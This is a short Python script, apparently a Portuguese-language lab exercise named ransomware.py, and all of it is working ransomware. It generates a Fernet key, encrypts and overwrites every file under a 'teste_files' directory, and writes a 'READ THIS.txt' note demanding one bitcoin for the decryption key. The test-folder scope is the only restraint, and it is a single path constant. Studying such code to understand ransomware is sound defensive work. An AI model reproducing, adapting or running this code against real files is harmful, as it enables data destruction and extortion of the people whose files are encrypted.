from cryptography.fernet import Fernet
import os

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DIRETORIO_TESTE = os.path.join(BASE_DIR, "teste_files")

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def criar_mensagem():
    with open("READ THIS.txt", "w")as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço X e o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

#Execução Principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(DIRETORIO_TESTE)
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem()
    print("Ransomware executado! Arquivos criptografados!")

if __name__=="__main__":
    main()